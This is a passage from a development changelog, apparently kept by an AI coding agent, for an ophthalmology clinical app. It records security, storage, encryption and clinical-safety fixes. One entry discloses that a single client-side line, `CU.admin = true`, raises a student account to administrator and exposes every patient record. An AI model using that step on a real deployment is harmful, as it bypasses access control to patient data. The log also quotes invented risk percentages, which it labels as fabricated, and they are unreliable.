**Medication checker now understands "no".** "No steroids" counted as a steroid
history; so did "denies hydroxychloroquine" and "allergic to doxycycline". Each
pushed the differential toward a drug-induced condition the patient could not
have.

The design follows one rule: missing a real drug exposure is far worse than
reporting one that is not there. So **nothing is silently dropped** — every drug
the note mentions still appears, labelled with how it was read. If the software
misreads a note, you can see that it misread it. Only the engine token is
withheld, and only for denials and allergies.

**"Stopped" still counts.** Steroid cataract, hydroxychloroquine maculopathy and
ethambutol optic neuropathy are all consequences of *past* drugs. Treating
"stopped" as "never" would have been the most dangerous thing that file could do.

**Binocular vision got a "Normal" button.** Measured in the browser: BV is the
heaviest step in the whole exam at 68 fields, and it had no shortcut — so a
completely normal BV screen had to be left blank, which in the record is
indistinguishable from "not assessed". Related fix: the step's completion rule
only recognised numbers, so a BV recorded as orthophoric and fusing still showed
as unassessed.

**A rule that now governs those buttons, and a flag for you.** A "Normal"
template may state a normal *result*. It must not invent a *measurement*. The new
BV template writes orthophoria, comitancy and fusion — never a stereo threshold
or an NPC distance. But the older va, iop and fundus templates predate this rule
and **do** write numbers: VA 6/6, IOP 15 mmHg, C:D 0.3. One click puts those in a
patient record whether or not the test was done. That is the same class as the
"plano" prescription bug fixed last week. **I have not changed it — that is a
clinical and medico-legal judgement, and it is yours.** Logged as CS-01.

**Five Phase 2 documents**, grounded in browser measurement rather than opinion:
Clinical Excellence Report, Clinical Safety Register, Human Factors Register,
Clinical Workflow Roadmap (ranked Top 200), Clinical Innovation Roadmap.

Measured, not estimated: 33 exam steps · 408 inputs, 126 dropdowns, 72 text
areas, 633 finding chips · 394 conditions across 9 domains, 63 urgent, 0
verified · glaucoma has 23 conditions against retina's 93.

Overall clinical score **6.3/10**. The reasoning engine scores 8 and is the best
thing in the product. The gaps are longitudinal care (no IOP trend, no field
progression) and multi-user safety.

694/694 tests pass, audit 0 FAIL.

## 2026-08-01 — Independent bug hunt: nothing found (after I corrected myself three times)

Drove the real app in a browser at three screen widths — desktop, tablet, phone
— rather than testing the test doubles. Signed up through the actual form,
opened a real exam, fired all four red-flag cases, rendered all five roles, and
round-tripped a patient through the real save path.

**Result: no defects.** 394 conditions, 63 red flags, every alert renders, every
role draws, storage round-trips, no console errors beyond the expected offline
network fetch.

Worth recording *how* that result was reached, because the first run reported
eighteen serious-looking failures and **every one of them was my probe being
wrong, not the app**:

- I called `runEngine()`; the function is `runDiagnosticEngine()`.
- I looked for the advisory panel while sitting on the home page; it lives on
  the exam page, in `#advEl`.
- I set RAPD as `V.pup`; the field is `V.pupil`.

Any of those, reported without checking, would have been a false alarm sending
you to look at working code. This is the same trap as the two false criticals in
the launch review, and it is why the rule stands: **check the probe before
believing the finding.**

## 2026-08-01 — Layer violations closed, a drug-matching bug fixed, and the docs made true

Continuing from recommendations to actual fixes.

**The engine's medication check was reporting drugs the patient wasn't taking.**
`js/medication-checker.js` had no tests at all, which matters because its output
is both shown to you as a medication review *and* fed into the diagnostic engine
as risk tokens. Matching was a plain substring search, so "chloroquine" matched
inside "hydroxychloroquine" — two separate entries. A patient on
hydroxychloroquine, which is very common in lupus and rheumatoid arthritis, was
listed as taking chloroquine as well. That is fabricated clinical information in
front of a clinician.

A drug name must now start at a word boundary. It may still continue, on
purpose: clinicians write "steroids" and "SSRIs", and refusing to match the
plural would mean *missing* a real drug exposure — the more dangerous mistake.

The same bug existed in a **second, independently written copy** inside
`js/ui-advisory.js`. Fixing one would have left the other wrong. Both now call
one function. A sweep for other duplicated logic across the codebase found only
one more instance, and it was harmless.

**The layering violations are gone.** A 40-line event bus (`js/events.js`) lets
the storage and sync layers report what happened without naming the screen that
reacts. Storage no longer builds its own warning banners; sync no longer calls
the home page by name; and `knowledge/age-classification.js` is clinical data
again rather than a file that wrote to browser storage.

**A sixth unprotected store, found on the way.** Your age-bracket decisions —
which age band each condition belongs to — were being written to a raw browser
key from inside the knowledge folder. No corruption check, no mirror, no backup,
and a failed write was silently swallowed. Now protected like everything else,
and migrated automatically.

**A bug my own tests missed and a browser probe caught:** recording an
age-bracket decision saved it correctly but never applied it to the live
knowledge base — only the admin screen remembered to re-apply. Any other route
would have stored a clinical decision that did nothing. Storing and applying are
now one operation.

**The documentation is true again.** `ARCHITECTURE.md` said v1.1 and 72 files
against an actual v1.4.0 and 97; its file inventory is now generated from the
code rather than hand-written, and four tests fail if it drifts again. The
twelve architectural decisions are written down for the first time in
`docs/adr/` — including two marked **NOT MADE** (regulatory classification, and
whether Entopic becomes managed multi-tenant SaaS) because those are decisions
being avoided rather than taken, and one marked **Accepted by accident**, which
is honestly what happened to roles-as-authorization.

Also: the console said "Entopic v1.0" for four releases, which is the wrong
answer to the first question support ever asks. Versions bumped to 1.4.0 / KB
1.3.1. Added `tools/serve.sh` for the rare case a browser refuses something on a
`file://` page.

**Left alone deliberately, and flagged for you:**
- The medication checker does not understand negation — "no steroids" still
  matches. Teaching it to suppress on negation risks hiding a real drug
  exposure, which is the dangerous direction. **Your call.**
- I did not build a structured logging system. Four boot messages in the console
  is right-sized for a solo-founder product; a logging framework would be
  over-engineering.

684/684 tests pass, audit 0 FAIL. Verified in a real browser: 394 conditions, 63
red flags, every alert renders, no new errors.

## 2026-08-01 — Five stores had no protection at all. Now they do.

Moving from the audit's recommendations to actually fixing them.

**What was wrong.** Which data gets encrypted, mirrored and backed up was
decided by three separate hand-written lists in three different files, with
nothing connecting them. So each time a feature was added, whoever wrote it
updated the one list they were looking at. The result, measured:

- the **audit trail** — who opened which record, the thing a clinic would have
  to produce as evidence — was encrypted and backed up but **never mirrored**,
  so clearing the browser destroyed it outright;
- **consents**, the **research corpus**, its **salt**, and **feedback** had
  **no protection of any kind** — not mirrored, not backed up. A new laptop
  meant the consent ledger, the whole accumulating research asset and every
  clinical-concern report simply did not come across;
- `registry_queue`, a dead store, was still being mirrored.

**What changed.** There is now one file, `js/data-classification.js`, that
states what every store is and how it must be protected. The mirror and the
backup read it directly, so a new store is protected by being declared rather
than by somebody remembering three files. All five gaps are closed, and the
restore path reads back everything the backup writes.

The consent ledger is *replaced* rather than merged on restore, deliberately:
merging means guessing whether a later withdrawal or a later grant is the true
state, and guessing wrong in the permissive direction would mean processing
data a patient had withdrawn. If it has to be wrong, it must be wrong in the
direction that processes less.

**A bug this found.** The research salt is stored as a bare text string, and
the mirror's safety check accepted only objects — so the salt would have been
silently refused. A corpus restored without its salt cannot be linked to
anything recorded afterwards, so the clinic's history would have quietly
detached from its present. Caught by deriving the shape rules from the same
declaration instead of hand-listing them.

**Also.** `storage.js` had grown to 1,219 lines doing four different jobs and
tripped its own complexity budget, so backup/export/restore moved into
`js/storage-backup.js` (Top-100 item 26). Three new contracts: the backup and
the restore must agree; every `<script src>` must resolve to a real file (a
typo there 404s silently and kills one module while the app still boots); and
every protected store must state why.

Verified in a real browser, not only in tests: all five stores now appear in
IndexedDB, the backup carries them, 394 conditions and 63 red flags intact.
650/650 tests pass. **KNOWN_DIVERGENCES is now empty** — it was nine.

## 2026-08-01 — Phase 1 addendum: the four sections I had skipped

The founder asked whether I had skipped parts of the audit. He was right, and
the omission was mine, not an accident of scope. Against the Phase 1 brief I
delivered steps 2–10, 12 and 14, and quietly dropped four things:

- **Step 1** asked for thirteen diagrams. I produced three.
- **Step 11** — documentation accuracy review and recommended ADRs — I skipped
  entirely.
- **Step 13** specified ten fields per recommendation. I gave the full format
  for three items and one-liners for the other five.
- **"Top 100 architectural improvements"** — I produced about sixteen and
  grouped the rest away. That one I compressed *deliberately* and should have
  said so rather than let the shorter list stand as if it were the answer.

`docs/PHASE1_ADDENDUM_DIAGRAMS_ADRS_TOP100.md` completes all four. Documentation
only — no production file changed, 644/644 tests unchanged, audit still 0 FAIL.

Three findings worth naming outside the document:

- **`ARCHITECTURE.md` is stale.** Its header claims v1.1 / 72 files against an
  actual v1.3.1 / 92 loaded files, and six modules shipped in the last two
  sessions (`build-info`, `research-corpus`, `insights`, `feedback`,
  `kb-signoffs`, `clinical-scales`) appear in it zero times.
- **The repository contains no ADRs at all.** Every significant decision —
  no build step, globals over modules, localStorage as the record store,
  roles-as-presentation — was made implicitly and is recoverable only by
  reading code. Twelve are now written down, including two marked **NOT MADE**
  and one, "roles are presentation, not authorization," marked
  **Accepted by accident**, which is what it actually was.
- **The state lifecycle of the `V` visit object** is the single strongest
  argument in the whole review for introducing a domain model. Drawing it was
  what made that obvious; the prose review had not.

The Top 100 totals roughly 4,900 hours (~2.5 engineer-years) to enterprise
grade. A five-item subset — the KB sign-off campaign, server-enforced
authorization, and the storage/domain seams — covers the launch blockers in
about 150.

## 2026-08-01 — CTO launch review: the review worklist was 53% larger than believed

Independent re-review that deliberately did not trust earlier sessions.
Full report: `docs/CTO_LAUNCH_REVIEW_2026-08-01.md`.

**The worklist was 394, not 257.** `knowledge/loader.js` stamped
`NEEDS_CLINICAL_REVIEW` onto the expansion batch only. The nine base domain
files carry no `review_status` field at all, so **137 conditions never entered
the review queue** and sat in a bucket labelled "Curated" — which reads as
"someone checked these". Nobody had. They are the original, most commonly hit
conditions: a routine dry-eye presentation returns three results and all three
were among them. The loader now fails closed: an entry whose review state is
unknown is unreviewed.

**The clinician could not see it.** Nothing indicated how much of the knowledge
base had been verified; drafted entries looked identical to signed ones. One
line now states it at the top of the differentials.

**Not fixed, because it cannot be fixed in the client:** a student account
becomes an administrator with one line (`CU.admin = true`), persists it, and
exports every record — proven by browser probe. The role system is a UI
convenience, not a security boundary. That is a blocker for multi-user clinics
and irrelevant for a single clinician on their own device.

**Verdict:** deploy to the founder's own clinic; sell to nobody until a
clinician has signed the knowledge base and a human other than its author has
read the code. Neither blocker is an engineering problem.

## 2026-07-31 — Verified risk scale, durable sign-offs, and two critical data-loss fixes

Four pieces of work. Full reports: `docs/TEST_AUDIT_2026-07-31.md`,
`docs/AI_CODE_REVIEW_2026-07-31.md`.

**AREDS risk scale — implemented, because it is genuinely valid.** The founder
asked for the quarantined calculators back on one condition: only if
scientifically valid, with fixed published numbers and clinician-entered
inputs. Researched both via PubMed. They split. The **AREDS Simplified Severity
Scale** (Ferris FL 3rd et al., AREDS Report No. 18, *Arch Ophthalmol*
2005;123(11):1570-4; PMID 16286620) qualifies exactly — the published abstract
states the whole algorithm and every figure. Implemented as **data plus a
generic evaluator**, not another hand-written calculator: the numbers live in
`knowledge/clinical-scales.js` with the citation and the verbatim source
sentence they were transcribed from, so a reviewer can diff the code against
the paper without leaving the app. It refuses to produce a risk until every
required input has an explicit yes/no per eye — recorded findings only
pre-suggest, they never score. **OHTS does not qualify** (Cox
proportional-hazards model; coefficients not published in reachable material)
and is recorded in `UNIMPLEMENTABLE_SCALES` with the reason, so no future
session re-derives it from memory.

**Sign-offs made durable, honest and portable.** Verification could be
destroyed: it lived in the KB content overlay, which is neither mirrored nor
backed up, so a cleared browser or a new laptop lost all of it. Verifying also
*froze* the condition's content, shadowing later KB improvements. And a
signature stayed attached even after the text changed. Sign-offs now live in
their own mirrored, backed-up store as attestations only, each carrying a
fingerprint of the content signed: matching fingerprint re-applies silently
(the admin is never asked twice); a changed one returns the condition to a
new **"Re-review (content changed)"** bucket showing who approved it before.
The workspace gained Save/Load/Bake buttons so the founder can move his own
work between machines without an engineer.

**T-1 (critical): a damaged store was silently overwritten.** Found by the test
audit. Truncating `entopic_patients` — what a crash mid-write leaves — made the
app show zero patients with no warning, and the next ordinary save destroyed
three real patients permanently. The IndexedDB mirror made it worse: its
recovery only fires when the key is *absent*, and it then copied the damaged
bytes over the last good copy. Root cause was `loadStore` treating "cannot
read" and "nothing there" as the same state. Now distinct: corrupt stores
refuse writes, the damaged bytes are quarantined, the mirror validates before
copying, and a red banner says what you are looking at is not what is on the
device.

**T-2 (critical): two windows destroyed a measurement.** Also found by the
audit. Two tabs on one machine, same visit: tab A's IOP reading vanished when
tab B saved, with no trace. The overwritten version is now preserved in full on
the record, attributed and audited, and the clinician is told. Merging is
deliberately not attempted — that is not something software should do to a
clinical record unsupervised.

551 tests passing (was 495), audit 0 FAIL.

---

## 2026-07-31 — AI-generated-code review: a file of invented clinical numbers, removed

A review of the repository specifically for the failure modes that AI-assisted
programming produces. Full report: `docs/AI_CODE_REVIEW_2026-07-31.md`.

**AI-1 (patient safety).** `risk-calc.js` (then in `js/`) — 369 lines, loaded on
every page, **called by nothing** — contained a home-made points score presented as the OHTS
glaucoma model and **nine invented risk percentages** (`~4%`, `~10%`, `~20%`,
`>30%` for glaucoma conversion; `~45% fellow eye`, `~30-50%`, `~18-25%`, `~1-5%`,
`<1%` for AMD progression). The real OHTS predictor is a Cox proportional-hazards
model, not a points score; those weights and percentages came from nowhere. Its
header read *"Simplified scoring based on published OHTS model"* — a sentence
that reads like a citation and cites nothing.

It never reached a clinician only because it was unreachable. Worse, a later
session noticed it was unwired and wrote a **test comment excusing it** ("pending
founder clinical verification"), turning a safety problem into a forgotten to-do.

Moved to `quarantine/risk-calc.UNVERIFIED.js` with a header stating exactly what
is wrong and what a clinician must supply to restore it; removed from the load
path. `tests/unverified-clinical-content.test.js` now fails if the quarantine
enters the load path, if the file returns to `js/`, if `index.html` points at a
file that isn't on disk, or if **any loaded module assigns a hard-coded
percentage to a risk/sensitivity/specificity-shaped field**. Verified red against
the original (it caught all nine), green after. **Nothing is deleted** — the
three calculators (OHTS, AREDS2, and a categorical ETDRS grading that contains no
invented numbers) are parked pending the founder's decision.

**AI-2 — one file-download, one localStorage write.** Four near-identical
download helpers had drifted across four sessions: one revoked its object URL
synchronously (can race the download), one never attached the anchor to the
document (historically fails in Firefox), only one logged the audit entry. And 18
of 31 `localStorage.setItem` calls swallowed their failure. Two of those were
real silent-loss paths: a clinician's **KB edit** could vanish while the editor
reported success, and `vaultSecretSet` resolved `true` unconditionally — directly
beneath a comment reading *"Never silently drop a secret we were asked to keep."*

New `js/browser-io.js` holds one `dlSaveAs()` and `lsSet/lsGet/lsRemove`. Reads
still never throw; **writes now return a boolean and raise the same
write-failure banner the patient-record store uses**. Browser-verified: a forced
`QuotaExceededError` returns `false` and shows "This device's local storage is
full."

**AI-3 — the 450 defensive guards, made checkable.** `typeof X === "function"`
appears 450 times over 186 names. Two proven defects came from guards that were
silently false (R-1 stored XSS; S-2 session token read as ciphertext). Rather
than delete 450 guards — a large, risky, low-value refactor —
`tests/generated-patterns.test.js` now asserts every guarded name resolves to
something real (global, `window.` export, injected parameter, or genuine host
global), plus one escaper, one downloader, and a pinned load order. All four
assertions were verified to go red against their specific defect and green after
restore.

**Divergence from the review's own recommendations.** Three larger refactors were
identified and deliberately **not** done: splitting `collectTokens()` (574 lines,
whose "SOURCE" comments literally run 1–9, 9b, 11, 10 — pure session drift),
breaking the `storage.js ↔ local-vault.js` cycle, and converging the three
competing export conventions. Each is real; each touches either the diagnostic
path or the record-encryption path; none has a behavioural benefit. They deserve
dedicated sessions with before/after golden-output proofs, not a bolt-on at the
end of a long one.

499 tests passing (was 495), `tools/audit.js` 0 FAIL, app boots clean with all
394 conditions loaded.

---

## 2026-07-30 — Session 11z: Refinement rounds across the storage/security layers

Five focused passes over the layers touched by the vault work, each verified
before moving on. The most important finding was a bug I had introduced:

**V-1 (critical, silent data loss).** The IndexedDB safety mirror backed up the
encrypted records but NOT the vault key wrapper. If localStorage were cleared —
exactly what the mirror exists to survive — recovery would restore ciphertext
while the wrapped data key stayed lost, making every patient record permanently
unreadable *even with the correct passphrase and the recovery code*. The wrapper
is now mirrored (wrapped key material only, so no new exposure). The regression
test reads the real `MIRROR_KEYS` out of `storage-mirror.js` instead of copying
it, so it genuinely fails if the wrapper is dropped again — confirmed by
removing it and watching the test go red.

**H-4 — encrypted backups.** Backup files were plaintext PHI: the weakest link
once the device itself was encrypted, and the copy most likely to travel. Admin
now offers an encrypted backup (AES-GCM-256, PBKDF2 from a backup passphrase),
deliberately **self-contained** rather than tied to the device vault — a backup
must restore onto a replacement machine that has no vault, which is the disaster
it exists for. The restore safety snapshot no longer writes plaintext PHI either.

**Cloud key gap closed.** With records encrypted locally, a stolen device gave up
nothing on disk — but the cached cloud-sync key sat beside them in the clear, so
the cloud copy was still decryptable. That key is now wrapped by the vault, and a
key cached before the vault existed is re-wrapped the first time the vault opens
(awaited, so the key is never reported ready while a plaintext copy remains).

**H-7 — audit truncation made visible.** The trail dropped its oldest 2000+
events silently. It now writes a marker into itself naming how many events went
and the period covered, warns the admin, and shows in the readiness panel.

**Safety property pinned:** a locked vault disarms cloud sync, so a locked device
can never push its (empty) reads over the clinic's cloud copy.

**Stability sweep:** every home tab × every role × encryption ON and OFF renders
clean with no page or console errors. 430 tests passing (was 376), build audit
0 FAIL. No engine, scoring, red-flag or offline-path change in any of it.

## 2026-07-30 — Session 11y: Encryption at rest, and the production-readiness fixes

Audited the build against "this must run in a real clinic tomorrow" across 18
areas, then fixed what blocked it. Full report: `docs/PRODUCTION_READINESS_2026-07-30.md`.

**The backend was dead on arrival (B-1).** A Supabase project built from
001–003 rejected *every* request from a signed-in clinician: the RLS helper
functions were revoked from PUBLIC (where `authenticated` inherited EXECUTE) and
never granted back, so every policy evaluation failed with "permission denied for
function is_clinic_member". Reproduced on real PostgreSQL 16, fixed in `004`, and
re-verified on a database built from scratch — clinic B now sees only clinic B's
patients, cannot write into clinic A, and `anon` is denied. `tests/db-grants.test.js`
guards it (confirmed the test fails without 004).

**Records are now encrypted at rest (B-4)** — `js/local-vault.js` + `js/ui-vault.js`.
Patients, visits, the audit trail and accounts are AES-GCM-256 ciphertext on disk.
Two design constraints drove it:

- *Sync reads vs async crypto.* The app reads records synchronously in hundreds of
  places. Rather than rewrite every call site, the vault decrypts once on unlock
  into an in-memory cache; reads stay synchronous, writes encrypt asynchronously
  and flush before the page can close.
- *A forgotten passphrase must not destroy records.* A random data key is wrapped
  twice — by the passphrase and by a 125-bit recovery code — so there are two
  independent ways back to the same data. Changing the passphrase re-wraps the key
  and never touches the records.

Migration verifies each store by decrypting it back before continuing, and rolls
back to plaintext if anything fails. A locked vault refuses reads *and* writes, so
it can never overwrite real records with an empty list. Disabling writes records
back in the clear — nothing here is a one-way door. 21 tests, real Web Crypto.

**Two real bugs surfaced while building it:** `vaultLock()` cleared the cache while
an encrypt-and-write was still in flight (losing the pending write), and — with
accounts encrypted — a locked device read zero users and would have offered
"create the first account" on a clinic terminal. Both fixed and pinned.

**Also fixed:** Supabase credentials and restore-from-backup were reachable by any
signed-in user (now admin-only, in a new Deployment panel with a live connection
test); open self-signup and no idle lock (one "clinic deployment mode" switch, plus
always-on login throttling); restore could silently wipe a clinic (now validated,
with before/after counts and an automatic safety snapshot); and the cloud client
dropped writes on 429/5xx instead of backing off.

**Divergence from the earlier audit:** I had recorded B-4 as "cannot be fixed in
the app — use full-disk encryption". That was too pessimistic; the envelope-key
design makes it safe to do properly. Disk encryption is still recommended as a
second layer, and the known limits (one shared clinic passphrase, the cached
cloud key still outside the vault) are documented rather than glossed.

No engine, scoring, red-flag or offline-path change — verified all red flags still
fire and scoring is byte-identical with encryption on. 417 tests passing (was 376).

## 2026-07-28 — Session 11w: Clinical Validation workspace (one discoverable place to verify the engine's logic)

**Why.** The founder (clinical authority) asked for a single, easy-to-follow
page where he can open any condition, *see the engine logic wired behind it*,
verify it, and edit/alter its tokens — the front door for the coming KB
expansion and the online push of verified updates. Two pieces already existed
but were **buried and shallow**: a rapid verify queue (`js/kb-review.js`, which
showed only required tokens + ICD + a Verify button) and the full token editor
(`js/ui-kb-editor.js`, reachable only via small buttons deep in the Admin tab).
Neither showed *what a token means in plain words* or *which exam input actually
produces it* — the exact "connected logic" the founder couldn't find before.

**What.** New bounded module `js/ui-validation.js` + page `pgValidation`
(consolidation, not a parallel system):

- **Master–detail workspace.** Left: all 394 conditions, searchable, filterable
  by status (Needs review / Verified / Curated) and by domain, each with a
  status badge and urgent flag; **provisional sorts first**. A progress header
  reads "*N of 394 clinically verified (%)*".
- **The missing wiring view.** Selecting a condition shows its plain-English
  summary, urgency, ICD — then every token grouped (Required / Supportive /
  Contradicting / Temporal / Tests) with, for each: the human name, its meaning
  in plain words (first alias from `TOKEN_DICTIONARY`), and **"Comes from:"** the
  exact exam input that produces it (mapped from `TOKEN_REGISTRY.sources`).
  A **required token that nothing produces** is flagged in red and summarised as
  a top-of-panel warning ("*this condition can never surface until wired*") —
  turning a silent dead-end into something the clinician can see and fix.
- **Verify + edit in one place.** "Verify ✓" reuses the *exact same*
  attestation path as the rapid queue (`kbRapidVerify`), so it feeds the
  existing sign-off → export (`knowledge/verified.js`) → publish pipeline
  unchanged. "Edit logic / tokens…" hands off to the existing KB editor for
  add/delete/modify (which re-stamps entries provisional, as it must).
- **Discoverable.** The Admin "Clinical validation" card now leads with **Open
  validation workspace** (rapid queue kept as a secondary quick-pass).

**Deliberately NOT done (flagged for the founder).** "Alternative / substitute
tokens" in the sense of true **OR-groups** ("any *one* of these findings
satisfies the requirement") is an **engine-semantics change** — today `req` is
AND (all required tokens must be present). That is architecture-committing, so
it is *not* bundled here; the panel says so plainly and points to the two safe
options that exist now (add a synonym in the token dictionary, or split the
condition). Recommend scoping OR-groups as its own phase-2 with a dedicated
design + tests before touching the engine. **No engine/scoring/alert logic was
changed in this session; offline path and red-flag firing untouched.**

**Verification.** 6 new pure-core tests (`tests/validation-workspace.test.js`):
plain-English meaning fallback, the producer/reachability lookup, the
unfireable-required-token detection, status bucketing, and the verified-first
sort — full suite **376/376 green** (was 371). Browser-verified on `file://`:
workspace opens, all 394 conditions list with correct counts (0 verified / 257
provisional / 137 curated), a selected condition renders its token wiring rows
and Verify + Edit actions, no feature console errors.

---

## 2026-07-26 — Session 11v: Fix the due-diligence Medium findings

Worked the remaining DD register. Where the correct fix needs the backend or a
large async rewrite, I did the real bounded mitigation and named what's left —
not a fake "done".

**M-5 — clinical numeric plausibility validation** (highest clinical value).
New `js/clinical-validators.js`: a fat-fingered IOP of 444, a cup:disc of 8, an
axis of 900 used to flow silently into the differential and the record. Now a
"Data check" section in the advisory panel flags physically impossible values
(error) and unusual-but-possible ones (soft warning) — **advisory, never
blocking**, so a real IOP of 58 is untouched. Bounds are physical/definitional,
not diagnostic thresholds, but still flagged `NEEDS_CLINICAL_REVIEW`. 9 tests.

**M-3 — delta push, not full-collection.** The old drain re-serialised and
re-POSTed *every* patient/visit on every save — a multi-MB body per
keystroke-save at a few thousand records. Now only records changed since their
last successful push are sent (tracked by `_cloud_updated` vs `updated`), and
pushed records are marked synced so the next drain skips them. Test-locked.

**M-2 — one KB load order.** The two Node loaders (`load-kb.js`,
`load-engine.js`) each carried their own file list and had drifted once. Both
now derive from a single `tools/lib/kb-load-order.js`; they can no longer
diverge (the existing guard test still holds).

**M-1 — Content-Security-Policy (defence in depth).** The full fix for tokens-
in-localStorage is httpOnly cookies via the backend; until then a CSP restricts
where anything can be exfiltrated to — `connect-src` limits network egress to
the app, the clinic's own Supabase, and Anthropic, and `object-src 'none'` /
`base-uri 'self'` close two more vectors. `script-src` keeps `'unsafe-inline'`
because the UI is built on inline handlers (the verified escaping discipline
guards that gap). **Verified the CSP does not break the offline `file://` app:**
engine runs, no violations, no console errors.

**M-4 — storage headroom, gracefully.** localStorage is a hard ceiling and the
old code hit it with a bare `alert()` at 100%. Now a proactive check warns at
80%, a storage meter shows headroom in the Admin panel, and the quota-exceeded
message is honest that records are safe in the IndexedDB mirror / cloud. The
full fix (async IndexedDB as the record store) is a larger migration, flagged.

**M-6 — contract tests for untested modules.** New `tests/module-contracts.test.js`
structurally pins `clinics.js` (every pack/step/field well-formed),
`certificates.js` (templates startable), `drawing-guide.js` (legend + rules),
`cloud-config.js` (the connect validator rejects junk) and `auth-crypto.js`
(salted, deterministic-per-salt, length-safe compare). Untested-file count
29 → 24 (the rest are pure-render UI, covered by browser E2E).

**M-7 — sync re-entrancy guard.** A save-drain and a poll-drain firing together
could both push the same dirty set; a per-kind in-flight flag serialises them.
The broader shared-global-state class of risk needs a proper state-store
refactor — named, not pretended-fixed.

**Verification:** suite **371/371** (25 new across M-3/M-5/M-6). Audit **0 FAIL**.
Browser-verified together: CSP clean on `file://`, data-check flags an impossible
IOP, the Admin storage meter + app-health render, no console errors.

---

## 2026-07-26 — Session 11u: Fix the due-diligence Critical + High findings

Worked the DD report's blockers in priority order. All fixes verified by running
the code (browser + Node + a throwaway Postgres), not by trusting the change.

### C-1 / C-2 — patient PII no longer leaves the device in the clear
New `js/cloud-crypto.js`. Records are encrypted with **AES-GCM-256** before sync;
the key is derived from a **clinic passphrase via PBKDF2** and never leaves the
device — the cloud is zero-knowledge with respect to PHI. An explicit **consent
gate** (default OFF) means no patient/visit row is pushed until the clinic turns
encrypted sync on *and* sets the passphrase. A consent + passphrase panel is in
the Cloud card; status shows `phi_off` / `phi_nokey` rather than looking synced
while withholding. **Browser-verified:** the pushed row contains no plaintext
name/MRN/DOB — ciphertext only — and round-trips back; a peer device with the
same passphrase decrypts; a wrong passphrase cannot. `tests/cloud-phi.test.js`.

### H-1 — live sync repaints again
`cloudRerender` targeted `page-home` (never existed); the element is `pgHome`.
Merged remote changes were invisible until manual navigation. Fixed.

### H-2 — no more silent clinical data loss
The merge compares timestamps as **epoch ms** (not lexicographically, which
broke on millis-vs-no-millis) and **never overwrites a locally-edited unpushed
record** — when both sides changed it records a surfaced conflict and keeps the
local edit. Locked by tests.

### H-3 — the LLM key need not be in the browser
`js/claude.js` now prefers a **server proxy** (`entopic_llm_proxy`) that holds
the key server-side; the browser calls it with no key at all. Direct-from-
browser is a fallback that warns loudly. Model is no longer hard-coded.
`server/llm-proxy.example.js` is a drop-in Cloudflare Worker / Vercel function
(with a PII tripwire as defence in depth).

### H-4 — global error boundary
`js/error-boundary.js` installs `error`/`unhandledrejection` handlers and wraps
the top-level renderers, so one thrown render is caught, logged, and shown as a
non-blocking recovery banner instead of a blank panel. `V`/`P` are never
discarded. Recent faults surface in the Admin panel. Browser-verified: a
throwing `renderAdvisory` no longer escapes.

### H-5 — admin gate off djb2
The super-admin credential moved to the same salted **PBKDF2-SHA-256** path as
user passwords, migrating the legacy djb2 default on next sign-in and erasing
it. The old synchronous check is now a hard denial. The Admin panel warns while
the built-in default is still in place. Browser-verified end to end.

### H-6 — referential integrity, offline-safe
`db/migrations/003`: a trigger **cascades a patient's soft-delete to its
visits** and an `orphan_visits` view surfaces any stragglers. A hard FK was
**deliberately not** added — offline records sync as independent rows and a FK
would reject a visit that races ahead of its patient; the trigger + view give
integrity without breaking sync. Client-side, deletes now propagate as
**tombstones** (a delete used to resurrect on the next pull) and the pull
honours them, sparing locally-edited rows.

### H-7 — immutable server audit trail
`db/migrations/003`: an **append-only `audit_log`** — insert + admin-select
policies only, no update/delete policy, so rows cannot be altered through the
API (verified: 0 update/delete policies on a live Postgres). `logAudit` now
also appends to it when signed in, best-effort and de-identified (action +
opaque ids, never a name/MRN/DOB).

**Verification:** all three migrations applied cleanly and idempotently on a
throwaway PostgreSQL 16, audit-log immutability and the cascade trigger + orphan
view confirmed. Suite **355/355** (16 new). Audit **0 FAIL**. No console errors.

**Remaining from the DD (Medium and below):** tokens-in-localStorage (needs the
backend session model), full-collection push instead of per-record delta,
localStorage as system-of-record, clinical numeric range validation, and the 29
untested UI modules. These are the next tranche, none of them a launch blocker.

---

## 2026-07-26 — Session 11s: Age brackets split, sidebar organised, whole-build audit

### 1. `young_age` split into paediatric and young adult ⚠ clinical
The KB had one token for "young" and the engine defined it as **under 18**. A
lot of conditions used it where a young ADULT is meant — which is why a
simulated optic-neuritis patient could be five years old.

| token | rule |
|---|---|
| `paediatric_age` | under 18 |
| `young_adult_age` | 18 – 39 |
| `young_age` | under 18 — **deprecated, rule unchanged** |

`young_age` keeps its exact old rule, so **not one differential moves** for a
condition that has not been reclassified. Only **15** conditions are pre-set:
the ones whose *name* literally states infancy or childhood (congenital,
infantile, neonatorum, of prematurity, juvenile, amblyopia). Even those carry
`NEEDS_CLINICAL_REVIEW`.

**83 conditions still need the founder's judgement** — Keratoconus, Optic
Neuritis, IIH and the rest are epidemiological calls, not text-matching, so
they are not mine to make. A new **Age brackets review screen** in the Admin
panel classifies each in one click and exports the decisions as a source file
to bake into the build.

Traps recorded rather than papered over: my first pass classified on a regex
and matched `ROP` inside "dyst**rop**hy", "hyd**rop**s", "at**rop**hy",
"exot**rop**ia" and "hype**rop**ia. And *Congenital* Hypertrophy of the RPE is
congenital by name but found at any age, so it is deliberately **not**
auto-classified.

### 2. The step list reads as stages, not one long list
Each stage of the exam (Registration, History, Examination, Investigations,
Assessment, Management, Documentation, plus any modules and clinics) is now its
own band: a clickable header that folds the group away, a **done/total count**,
and a hairline accent colour so the eye finds "Examination" without reading.
Folded state is remembered per user across visits — a clinician who never runs
Investigations should not have to fold it every exam. A group holding the step
being worked on always opens regardless, and a folded group with unexamined
sections shows a dot so nothing hides silently. The accents are a thin left
rule only: the panel stays monochrome, and no colour carries clinical meaning.

### 3. Whole-build audit — `node tools/audit.js`
One command that inspects the real build rather than the documentation: load
order, syntax and hygiene, handler wiring, KB structure, token registry, red
flags, the evidence gate, determinism, the offline invariant, engine speed,
security, privacy, escaping, backup/restore, test coverage and doc accuracy.
Non-zero exit on any FAIL, so it can gate a release. Full write-up in
`docs/AUDIT_2026-07-26.md`.

**Result: 0 FAIL · 1 WARN · 19 info.** What it caught:

- ⚠ **Passwords were stored in plaintext.** `doSetup()` wrote `password: pw`
  into local storage; `doLogin()` compared with `===`. A copied device, an
  exported backup or a synced file handed over every user's actual password —
  which matters well beyond Entopic, because people reuse passwords.
  **Fixed** (`js/auth-crypto.js`): random 16-byte salt, **PBKDF2-SHA-256 at
  120,000 iterations** via Web Crypto (which works on `file://`, so it stays
  fully offline), constant-time comparison, and username-only lookup so a wrong
  username and a wrong password fail identically. Legacy accounts upgrade
